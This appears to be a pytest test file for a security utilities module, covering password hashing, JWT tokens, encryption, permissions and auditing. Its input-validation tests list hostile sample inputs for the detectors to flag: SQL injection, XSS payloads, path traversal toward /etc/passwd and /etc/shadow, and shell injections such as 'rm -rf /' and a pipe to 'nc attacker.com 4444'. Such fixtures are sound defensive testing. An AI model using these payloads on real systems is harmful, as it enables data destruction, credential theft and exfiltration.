"""安全工具测试模块

本模块包含安全相关工具函数的单元测试，测试密码哈希、JWT令牌、
加密解密、输入验证、权限检查等安全功能。
"""

import pytest
from datetime import datetime, timedelta
from unittest.mock import Mock, patch
import jwt
import bcrypt
from cryptography.fernet import Fernet

from src.utils.security import (
    PasswordManager, JWTManager, EncryptionManager,
    InputValidator, PermissionChecker, SecurityAuditor
)
from src.core.exceptions import SecurityError, ValidationError
from src.models.user import User, UserRole


class TestPasswordManager:
    """密码管理器测试类
    
    测试密码哈希、验证、强度检查等功能。
    """
    
    def test_password_hashing(self):
        """测试密码哈希"""
        password = "test_password_123"
        
        # 测试哈希生成
        hashed = PasswordManager.hash_password(password)
        assert hashed is not None
        assert hashed != password
        assert len(hashed) > 50  # bcrypt哈希长度
        
        # 测试哈希验证
        assert PasswordManager.verify_password(password, hashed) is True
        assert PasswordManager.verify_password("wrong_password", hashed) is False
    
    def test_password_strength_validation(self):
        """测试密码强度验证"""
        # 测试强密码
        strong_passwords = [
            "StrongPass123!",
            "MySecure@Password2023",
            "Complex#Pass$word789"
        ]
        
        for password in strong_passwords:
            result = PasswordManager.validate_password_strength(password)
            assert result["is_valid"] is True
            assert result["score"] >= 3
        
        # 测试弱密码
        weak_passwords = [
            "123456",
            "password",
            "abc123",
            "qwerty"
        ]
        
        for password in weak_passwords:
            result = PasswordManager.validate_password_strength(password)
            assert result["is_valid"] is False
            assert result["score"] < 3
            assert len(result["suggestions"]) > 0
    
    def test_password_requirements(self):
        """测试密码要求检查"""
        # 测试长度要求
        short_password = "Ab1!"
        result = PasswordManager.check_password_requirements(short_password)
        assert "length" in result["failed_requirements"]
        
        # 测试字符类型要求
        no_uppercase = "lowercase123!"
        result = PasswordManager.check_password_requirements(no_uppercase)
        assert "uppercase" in result["failed_requirements"]
        
        no_lowercase = "UPPERCASE123!"
        result = PasswordManager.check_password_requirements(no_lowercase)
        assert "lowercase" in result["failed_requirements"]
        
        no_digit = "NoDigitPassword!"
        result = PasswordManager.check_password_requirements(no_digit)
        assert "digit" in result["failed_requirements"]
        
        no_special = "NoSpecialChar123"
        result = PasswordManager.check_password_requirements(no_special)
        assert "special_char" in result["failed_requirements"]
        
        # 测试符合所有要求的密码
        valid_password = "ValidPassword123!"
        result = PasswordManager.check_password_requirements(valid_password)
        assert len(result["failed_requirements"]) == 0
        assert result["is_valid"] is True
    
    def test_password_history_check(self):
        """测试密码历史检查"""
        user_id = 1
        old_passwords = [
            "OldPassword1!",
            "OldPassword2!",
            "OldPassword3!"
        ]
        
        # 模拟密码历史
        with patch.object(PasswordManager, '_get_password_history') as mock_history:
            mock_history.return_value = [PasswordManager.hash_password(pwd) for pwd in old_passwords]
            
            # 测试重复密码
            assert PasswordManager.is_password_reused(user_id, "OldPassword1!") is True
            assert PasswordManager.is_password_reused(user_id, "OldPassword2!") is True
            
            # 测试新密码
            assert PasswordManager.is_password_reused(user_id, "NewPassword123!") is False
    
    def test_password_expiration(self):
        """测试密码过期检查"""
        # 测试未过期密码
        recent_date = datetime.utcnow() - timedelta(days=30)
        assert PasswordManager.is_password_expired(recent_date, max_age_days=90) is False
        
        # 测试过期密码
        old_date = datetime.utcnow() - timedelta(days=100)
        assert PasswordManager.is_password_expired(old_date, max_age_days=90) is True
        
        # 测试临近过期密码
        near_expiry = datetime.utcnow() - timedelta(days=85)
        result = PasswordManager.check_password_expiry(near_expiry, max_age_days=90)
        assert result["is_expired"] is False
        assert result["days_until_expiry"] <= 5
        assert result["should_warn"] is True


class TestJWTManager:
    """JWT管理器测试类
    
    测试JWT令牌的生成、验证、刷新等功能。
    """
    
    def test_token_generation(self):
        """测试令牌生成"""
        user_data = {
            "user_id": 1,
            "username": "testuser",
            "email": "test@example.com",
            "role": "user"
        }
        
        # 测试访问令牌生成
        access_token = JWTManager.generate_access_token(user_data)
        assert access_token is not None
        assert isinstance(access_token, str)
        
        # 测试刷新令牌生成
        refresh_token = JWTManager.generate_refresh_token(user_data)
        assert refresh_token is not None
        assert isinstance(refresh_token, str)
        assert refresh_token != access_token
    
    def test_token_validation(self):
        """测试令牌验证"""
        user_data = {
            "user_id": 1,
            "username": "testuser",
            "email": "test@example.com",
            "role": "user"
        }
        
        # 生成令牌
        access_token = JWTManager.generate_access_token(user_data)
        
        # 测试有效令牌验证
        payload = JWTManager.verify_token(access_token)
        assert payload is not None
        assert payload["user_id"] == 1
        assert payload["username"] == "testuser"
        assert payload["role"] == "user"
        
        # 测试无效令牌
        invalid_token = "invalid.token.here"
        with pytest.raises(SecurityError):
            JWTManager.verify_token(invalid_token)
    
    def test_token_expiration(self):
        """测试令牌过期"""
        user_data = {"user_id": 1, "username": "testuser"}
        
        # 生成短期令牌（1秒过期）
        with patch.object(JWTManager, 'ACCESS_TOKEN_EXPIRE_MINUTES', 1/60):  # 1秒
            token = JWTManager.generate_access_token(user_data)
            
            # 立即验证应该成功
            payload = JWTManager.verify_token(token)
            assert payload is not None
            
            # 等待过期后验证应该失败
            import time
            time.sleep(2)
            
            with pytest.raises(SecurityError, match="expired"):
                JWTManager.verify_token(token)
    
    def test_token_refresh(self):
        """测试令牌刷新"""
        user_data = {
            "user_id": 1,
            "username": "testuser",
            "email": "test@example.com"
        }
        
        # 生成刷新令牌
        refresh_token = JWTManager.generate_refresh_token(user_data)
        
        # 使用刷新令牌生成新的访问令牌
        new_tokens = JWTManager.refresh_access_token(refresh_token)
        
        assert "access_token" in new_tokens
        assert "refresh_token" in new_tokens
        assert new_tokens["access_token"] != refresh_token
        
        # 验证新令牌
        payload = JWTManager.verify_token(new_tokens["access_token"])
        assert payload["user_id"] == 1
        assert payload["username"] == "testuser"
    
    def test_token_blacklist(self):
        """测试令牌黑名单"""
        user_data = {"user_id": 1, "username": "testuser"}
        token = JWTManager.generate_access_token(user_data)
        
        # 令牌应该有效
        payload = JWTManager.verify_token(token)
        assert payload is not None
        
        # 将令牌加入黑名单
        JWTManager.blacklist_token(token)
        
        # 黑名单中的令牌应该无效
        with pytest.raises(SecurityError, match="blacklisted"):
            JWTManager.verify_token(token)
        
        # 检查令牌是否在黑名单中
        assert JWTManager.is_token_blacklisted(token) is True
    
    def test_token_claims(self):
        """测试令牌声明"""
        user_data = {
            "user_id": 1,
            "username": "testuser",
            "role": "admin",
            "permissions": ["read", "write", "delete"]
        }
        
        # 生成包含自定义声明的令牌
        token = JWTManager.generate_access_token(
            user_data,
            additional_claims={
                "scope": "api:full",
                "tenant_id": "tenant_123"
            }
        )
        
        # 验证声明
        payload = JWTManager.verify_token(token)
        assert payload["scope"] == "api:full"
        assert payload["tenant_id"] == "tenant_123"
        assert payload["permissions"] == ["read", "write", "delete"]


class TestEncryptionManager:
    """加密管理器测试类
    
    测试数据加密、解密、密钥管理等功能。
    """
    
    def test_symmetric_encryption(self):
        """测试对称加密"""
        plaintext = "这是需要加密的敏感数据"
        
        # 测试加密
        encrypted_data = EncryptionManager.encrypt(plaintext)
        assert encrypted_data is not None
        assert encrypted_data != plaintext
        assert isinstance(encrypted_data, bytes)
        
        # 测试解密
        decrypted_data = EncryptionManager.decrypt(encrypted_data)
        assert decrypted_data == plaintext
    
    def test_encryption_with_custom_key(self):
        """测试使用自定义密钥加密"""
        plaintext = "测试数据"
        custom_key = Fernet.generate_key()
        
        # 使用自定义密钥加密
        encrypted_data = EncryptionManager.encrypt(plaintext, key=custom_key)
        
        # 使用相同密钥解密
        decrypted_data = EncryptionManager.decrypt(encrypted_data, key=custom_key)
        assert decrypted_data == plaintext
        
        # 使用错误密钥解密应该失败
        wrong_key = Fernet.generate_key()
        with pytest.raises(SecurityError):
            EncryptionManager.decrypt(encrypted_data, key=wrong_key)
    
    def test_field_level_encryption(self):
        """测试字段级加密"""
        sensitive_fields = {
            "ssn": "123-45-6789",
            "credit_card": "4111-1111-1111-1111",
            "phone": "+1-555-123-4567"
        }
        
        # 加密敏感字段
        encrypted_fields = EncryptionManager.encrypt_fields(sensitive_fields)
        
        for field_name, encrypted_value in encrypted_fields.items():
            assert encrypted_value != sensitive_fields[field_name]
            assert isinstance(encrypted_value, str)  # Base64编码后的字符串
        
        # 解密字段
        decrypted_fields = EncryptionManager.decrypt_fields(encrypted_fields)
        
        for field_name, decrypted_value in decrypted_fields.items():
            assert decrypted_value == sensitive_fields[field_name]
    
    def test_key_rotation(self):
        """测试密钥轮换"""
        plaintext = "测试密钥轮换"
        
        # 使用旧密钥加密
        old_key = EncryptionManager.get_current_key()
        encrypted_data = EncryptionManager.encrypt(plaintext)
        
        # 轮换密钥
        new_key = EncryptionManager.rotate_key()
        assert new_key != old_key
        
        # 使用新密钥应该无法解密旧数据
        with pytest.raises(SecurityError):
            EncryptionManager.decrypt(encrypted_data)
        
        # 使用旧密钥解密
        decrypted_data = EncryptionManager.decrypt(encrypted_data, key=old_key)
        assert decrypted_data == plaintext
        
        # 重新加密数据
        re_encrypted_data = EncryptionManager.re_encrypt(encrypted_data, old_key, new_key)
        
        # 使用新密钥解密
        decrypted_data = EncryptionManager.decrypt(re_encrypted_data)
        assert decrypted_data == plaintext
    
    def test_encryption_metadata(self):
        """测试加密元数据"""
        plaintext = "带元数据的加密测试"
        metadata = {
            "algorithm": "AES-256",
            "created_at": datetime.utcnow().isoformat(),
            "created_by": "user_123"
        }
        
        # 加密并包含元数据
        encrypted_result = EncryptionManager.encrypt_with_metadata(plaintext, metadata)
        
        assert "data" in encrypted_result
        assert "metadata" in encrypted_result
        assert encrypted_result["metadata"]["algorithm"] == "AES-256"
        
        # 解密并验证元数据
        decrypted_result = EncryptionManager.decrypt_with_metadata(encrypted_result)
        
        assert decrypted_result["data"] == plaintext
        assert decrypted_result["metadata"]["algorithm"] == "AES-256"
        assert decrypted_result["metadata"]["created_by"] == "user_123"


class TestInputValidator:
    """输入验证器测试类
    
    测试各种输入验证功能，防止注入攻击等安全问题。
    """
    
    def test_sql_injection_detection(self):
        """测试SQL注入检测"""
        # 正常输入
        safe_inputs = [
            "john_doe",
            "user@example.com",
            "正常的中文输入",
            "123456"
        ]
        
        for input_text in safe_inputs:
            assert InputValidator.contains_sql_injection(input_text) is False
        
        # SQL注入尝试
        malicious_inputs = [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "admin'--",
            "1; DELETE FROM users WHERE 1=1; --",
            "UNION SELECT * FROM passwords"
        ]
        
        for input_text in malicious_inputs:
            assert InputValidator.contains_sql_injection(input_text) is True
    
    def test_xss_detection(self):
        """测试XSS攻击检测"""
        # 正常输入
        safe_inputs = [
            "Hello World",
            "<p>正常的HTML段落</p>",
            "用户输入的普通文本",
            "email@domain.com"
        ]
        
        for input_text in safe_inputs:
            assert InputValidator.contains_xss(input_text) is False
        
        # XSS攻击尝试
        malicious_inputs = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "<iframe src='javascript:alert(1)'></iframe>",
            "<svg onload=alert('XSS')></svg>"
        ]
        
        for input_text in malicious_inputs:
            assert InputValidator.contains_xss(input_text) is True
    
    def test_path_traversal_detection(self):
        """测试路径遍历攻击检测"""
        # 正常路径
        safe_paths = [
            "documents/file.pdf",
            "uploads/images/photo.jpg",
            "data/reports/2023/report.xlsx"
        ]
        
        for path in safe_paths:
            assert InputValidator.contains_path_traversal(path) is False
        
        # 路径遍历尝试
        malicious_paths = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "....//....//....//etc/shadow",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd"
        ]
        
        for path in malicious_paths:
            assert InputValidator.contains_path_traversal(path) is True
    
    def test_command_injection_detection(self):
        """测试命令注入检测"""
        # 正常输入
        safe_inputs = [
            "filename.txt",
            "user_data_2023",
            "report-final.pdf"
        ]
        
        for input_text in safe_inputs:
            assert InputValidator.contains_command_injection(input_text) is False
        
        # 命令注入尝试
        malicious_inputs = [
            "file.txt; rm -rf /",
            "data.csv && cat /etc/passwd",
            "report.pdf | nc attacker.com 4444",
            "$(whoami)",
            "`id`",
            "file.txt\nrm -rf /"
        ]
        
        for input_text in malicious_inputs:
            assert InputValidator.contains_command_injection(input_text) is True
    
    def test_input_sanitization(self):
        """测试输入清理"""
        # 测试HTML清理
        html_input = "<script>alert('xss')</script><p>正常内容</p>"
        sanitized_html = InputValidator.sanitize_html(html_input)
        assert "<script>" not in sanitized_html
        assert "<p>正常内容</p>" in sanitized_html
        
        # 测试SQL清理
        sql_input = "user'; DROP TABLE users; --"
        sanitized_sql = InputValidator.sanitize_sql(sql_input)
        assert "DROP TABLE" not in sanitized_sql
        assert "--" not in sanitized_sql
        
        # 测试文件名清理
        filename = "../../../etc/passwd.txt"
        sanitized_filename = InputValidator.sanitize_filename(filename)
        assert "../" not in sanitized_filename
        assert sanitized_filename == "passwd.txt"
    
    def test_input_validation_rules(self):
        """测试输入验证规则"""
        # 邮箱验证
        valid_emails = ["user@example.com", "test.email+tag@domain.co.uk"]
        invalid_emails = ["invalid-email", "@domain.com", "user@"]
        
        for email in valid_emails:
            assert InputValidator.is_valid_email(email) is True
        
        for email in invalid_emails:
            assert InputValidator.is_valid_email(email) is False
        
        # URL验证
        valid_urls = ["https://example.com", "http://localhost:8080/path"]
        invalid_urls = ["not-a-url", "ftp://example.com", "javascript:alert(1)"]
        
        for url in valid_urls:
            assert InputValidator.is_valid_url(url) is True
        
        for url in invalid_urls:
            assert InputValidator.is_valid_url(url) is False
        
        # 用户名验证
        valid_usernames = ["user123", "test_user", "admin"]
        invalid_usernames = ["user@name", "<script>", "user name"]
        
        for username in valid_usernames:
            assert InputValidator.is_valid_username(username) is True
        
        for username in invalid_usernames:
            assert InputValidator.is_valid_username(username) is False


class TestPermissionChecker:
    """权限检查器测试类
    
    测试用户权限验证、角色检查、资源访问控制等功能。
    """
    
    def test_role_based_access_control(self):
        """测试基于角色的访问控制"""
        # 创建测试用户
        admin_user = User(
            username="admin",
            email="admin@example.com",
            role=UserRole.ADMIN
        )
        
        regular_user = User(
            username="user",
            email="user@example.com",
            role=UserRole.USER
        )
        
        # 测试管理员权限
        assert PermissionChecker.has_role(admin_user, UserRole.ADMIN) is True
        assert PermissionChecker.has_role(admin_user, UserRole.USER) is True  # 管理员包含用户权限
        
        # 测试普通用户权限
        assert PermissionChecker.has_role(regular_user, UserRole.USER) is True
        assert PermissionChecker.has_role(regular_user, UserRole.ADMIN) is False
    
    def test_permission_based_access_control(self):
        """测试基于权限的访问控制"""
        user = User(
            username="testuser",
            email="test@example.com",
            role=UserRole.USER
        )
        
        # 设置用户权限
        user_permissions = ["read:documents", "write:documents", "read:knowledge_base"]
        
        with patch.object(PermissionChecker, '_get_user_permissions') as mock_perms:
            mock_perms.return_value = user_permissions
            
            # 测试权限检查
            assert PermissionChecker.has_permission(user, "read:documents") is True
            assert PermissionChecker.has_permission(user, "write:documents") is True
            assert PermissionChecker.has_permission(user, "delete:documents") is False
            assert PermissionChecker.has_permission(user, "admin:system") is False
    
    def test_resource_ownership_check(self):
        """测试资源所有权检查"""
        user = User(id=1, username="owner", email="owner@example.com")
        other_user = User(id=2, username="other", email="other@example.com")
        
        # 模拟资源
        resource = Mock()
        resource.user_id = 1
        resource.id = 100
        
        # 测试所有者访问
        assert PermissionChecker.is_resource_owner(user, resource) is True
        
        # 测试非所有者访问
        assert PermissionChecker.is_resource_owner(other_user, resource) is False
    
    def test_resource_sharing_permissions(self):
        """测试资源共享权限"""
        owner = User(id=1, username="owner", email="owner@example.com")
        shared_user = User(id=2, username="shared", email="shared@example.com")
        other_user = User(id=3, username="other", email="other@example.com")
        
        resource_id = 100
        
        # 模拟共享权限
        sharing_permissions = {
            resource_id: {
                2: ["read", "write"],  # shared_user有读写权限
            }
        }
        
        with patch.object(PermissionChecker, '_get_sharing_permissions') as mock_sharing:
            mock_sharing.return_value = sharing_permissions
            
            # 测试所有者权限（总是有全部权限）
            assert PermissionChecker.can_access_resource(owner, resource_id, "read") is True
            assert PermissionChecker.can_access_resource(owner, resource_id, "write") is True
            assert PermissionChecker.can_access_resource(owner, resource_id, "delete") is True
            
            # 测试共享用户权限
            assert PermissionChecker.can_access_resource(shared_user, resource_id, "read") is True
            assert PermissionChecker.can_access_resource(shared_user, resource_id, "write") is True
            assert PermissionChecker.can_access_resource(shared_user, resource_id, "delete") is False
            
            # 测试其他用户权限
            assert PermissionChecker.can_access_resource(other_user, resource_id, "read") is False
            assert PermissionChecker.can_access_resource(other_user, resource_id, "write") is False
    
    def test_api_rate_limiting(self):
        """测试API速率限制"""
        user_id = 1
        api_endpoint = "/api/documents"
        
        # 测试正常请求
        for i in range(5):  # 假设限制是每分钟10次
            assert PermissionChecker.check_rate_limit(user_id, api_endpoint) is True
        
        # 模拟超出限制
        with patch.object(PermissionChecker, '_get_request_count') as mock_count:
            mock_count.return_value = 15  # 超出10次限制
            
            assert PermissionChecker.check_rate_limit(user_id, api_endpoint) is False
            
            # 检查限制信息
            limit_info = PermissionChecker.get_rate_limit_info(user_id, api_endpoint)
            assert limit_info["exceeded"] is True
            assert limit_info["reset_time"] is not None
    
    def test_ip_whitelist_blacklist(self):
        """测试IP白名单和黑名单"""
        # 测试白名单
        whitelist_ips = ["192.168.1.100", "10.0.0.0/8"]
        
        with patch.object(PermissionChecker, '_get_ip_whitelist') as mock_whitelist:
            mock_whitelist.return_value = whitelist_ips
            
            assert PermissionChecker.is_ip_allowed("192.168.1.100") is True
            assert PermissionChecker.is_ip_allowed("10.1.1.1") is True  # 在10.0.0.0/8范围内
            assert PermissionChecker.is_ip_allowed("203.0.113.1") is False
        
        # 测试黑名单
        blacklist_ips = ["203.0.113.0/24", "198.51.100.50"]
        
        with patch.object(PermissionChecker, '_get_ip_blacklist') as mock_blacklist:
            mock_blacklist.return_value = blacklist_ips
            
            assert PermissionChecker.is_ip_blocked("203.0.113.10") is True  # 在黑名单范围内
            assert PermissionChecker.is_ip_blocked("198.51.100.50") is True
            assert PermissionChecker.is_ip_blocked("192.168.1.1") is False


class TestSecurityAuditor:
    """安全审计器测试类
    
    测试安全事件记录、异常检测、合规性检查等功能。
    """
    
    def test_security_event_logging(self):
        """测试安全事件记录"""
        user_id = 1
        ip_address = "192.168.1.100"
        user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        
        # 记录登录成功事件
        SecurityAuditor.log_login_success(user_id, ip_address, user_agent)
        
        # 记录登录失败事件
        SecurityAuditor.log_login_failure("invalid_user", ip_address, "Invalid credentials")
        
        # 记录权限违规事件
        SecurityAuditor.log_permission_violation(
            user_id, "access_denied", "/admin/users", "Insufficient privileges"
        )
        
        # 记录可疑活动
        SecurityAuditor.log_suspicious_activity(
            user_id, "multiple_failed_logins", 
            {"failed_attempts": 5, "time_window": "5 minutes"}
        )
        
        # 验证事件记录
        with patch.object(SecurityAuditor, '_get_security_logs') as mock_logs:
            mock_logs.return_value = [
                {"event_type": "login_success", "user_id": user_id},
                {"event_type": "login_failure", "username": "invalid_user"},
                {"event_type": "permission_violation", "user_id": user_id},
                {"event_type": "suspicious_activity", "user_id": user_id}
            ]
            
            logs = SecurityAuditor.get_user_security_logs(user_id)
            assert len(logs) == 3  # 排除login_failure（不同用户）
    
    def test_anomaly_detection(self):
        """测试异常检测"""
        user_id = 1
        
        # 模拟正常行为模式
        normal_pattern = {
            "login_times": ["09:00", "13:00", "17:00"],
            "login_locations": ["192.168.1.100", "192.168.1.101"],
            "api_usage": {"avg_requests_per_hour": 50}
        }
        
        with patch.object(SecurityAuditor, '_get_user_behavior_pattern') as mock_pattern:
            mock_pattern.return_value = normal_pattern
            
            # 测试正常行为
            normal_activity = {
                "login_time": "09:30",
                "ip_address": "192.168.1.100",
                "requests_per_hour": 45
            }
            
            anomaly_score = SecurityAuditor.detect_anomaly(user_id, normal_activity)
            assert anomaly_score < 0.5  # 低异常分数
            
            # 测试异常行为
            suspicious_activity = {
                "login_time": "03:00",  # 异常时间
                "ip_address": "203.0.113.1",  # 异常位置
                "requests_per_hour": 500  # 异常请求量
            }
            
            anomaly_score = SecurityAuditor.detect_anomaly(user_id, suspicious_activity)
            assert anomaly_score > 0.7  # 高异常分数
    
    def test_brute_force_detection(self):
        """测试暴力破解检测"""
        ip_address = "203.0.113.1"
        username = "admin"
        
        # 模拟多次失败登录
        failed_attempts = []
        for i in range(10):
            attempt = {
                "timestamp": datetime.utcnow() - timedelta(minutes=i),
                "ip_address": ip_address,
                "username": username,
                "success": False
            }
            failed_attempts.append(attempt)
        
        with patch.object(SecurityAuditor, '_get_recent_login_attempts') as mock_attempts:
            mock_attempts.return_value = failed_attempts
            
            # 检测暴力破解
            is_brute_force = SecurityAuditor.detect_brute_force_attack(ip_address, username)
            assert is_brute_force is True
            
            # 获取攻击详情
            attack_info = SecurityAuditor.get_brute_force_info(ip_address, username)
            assert attack_info["failed_attempts"] == 10
            assert attack_info["time_window"] <= 10  # 10分钟内
            assert attack_info["should_block"] is True
    
    def test_compliance_checking(self):
        """测试合规性检查"""
        # 测试密码策略合规性
        password_policy = {
            "min_length": 8,
            "require_uppercase": True,
            "require_lowercase": True,
            "require_digits": True,
            "require_special_chars": True,
            "max_age_days": 90
        }
        
        user_passwords = [
            {"password": "WeakPass", "created_at": datetime.utcnow() - timedelta(days=100)},
            {"password": "StrongPass123!", "created_at": datetime.utcnow() - timedelta(days=30)}
        ]
        
        compliance_result = SecurityAuditor.check_password_compliance(
            user_passwords, password_policy
        )
        
        assert compliance_result["compliant"] is False
        assert "expired_passwords" in compliance_result["violations"]
        assert "weak_passwords" in compliance_result["violations"]
        
        # 测试访问日志合规性
        access_logs = [
            {"user_id": 1, "action": "read", "resource": "document_1", "timestamp": datetime.utcnow()},
            {"user_id": 1, "action": "delete", "resource": "document_2", "timestamp": datetime.utcnow()}
        ]
        
        retention_policy = {"retention_days": 365, "require_approval_for_delete": True}
        
        compliance_result = SecurityAuditor.check_access_log_compliance(
            access_logs, retention_policy
        )
        
        # 应该检测到未经批准的删除操作
        assert "unapproved_deletions" in compliance_result["violations"]
    
    def test_security_metrics(self):
        """测试安全指标统计"""
        # 模拟安全事件数据
        security_events = [
            {"event_type": "login_success", "timestamp": datetime.utcnow()},
            {"event_type": "login_failure", "timestamp": datetime.utcnow()},
            {"event_type": "permission_violation", "timestamp": datetime.utcnow()},
            {"event_type": "suspicious_activity", "timestamp": datetime.utcnow()}
        ]
        
        with patch.object(SecurityAuditor, '_get_security_events') as mock_events:
            mock_events.return_value = security_events
            
            # 获取安全指标
            metrics = SecurityAuditor.get_security_metrics()
            
            assert "total_events" in metrics
            assert "event_types" in metrics
            assert "success_rate" in metrics
            assert "threat_level" in metrics
            
            assert metrics["total_events"] == 4
            assert metrics["event_types"]["login_success"] == 1
            assert metrics["event_types"]["login_failure"] == 1
            assert metrics["success_rate"] == 0.5  # 1成功/2总登录尝试
    
    def test_security_report_generation(self):
        """测试安全报告生成"""
        start_date = datetime.utcnow() - timedelta(days=30)
        end_date = datetime.utcnow()
        
        # 生成安全报告
        report = SecurityAuditor.generate_security_report(start_date, end_date)
        
        # 验证报告结构
        assert "summary" in report
        assert "login_statistics" in report
        assert "security_violations" in report
        assert "anomaly_detections" in report
        assert "compliance_status" in report
        assert "recommendations" in report
        
        # 验证摘要信息
        summary = report["summary"]
        assert "total_users" in summary
        assert "total_logins" in summary
        assert "failed_logins" in summary
        assert "security_incidents" in summary
        
        # 验证建议
        recommendations = report["recommendations"]
        assert isinstance(recommendations, list)
        assert len(recommendations) > 0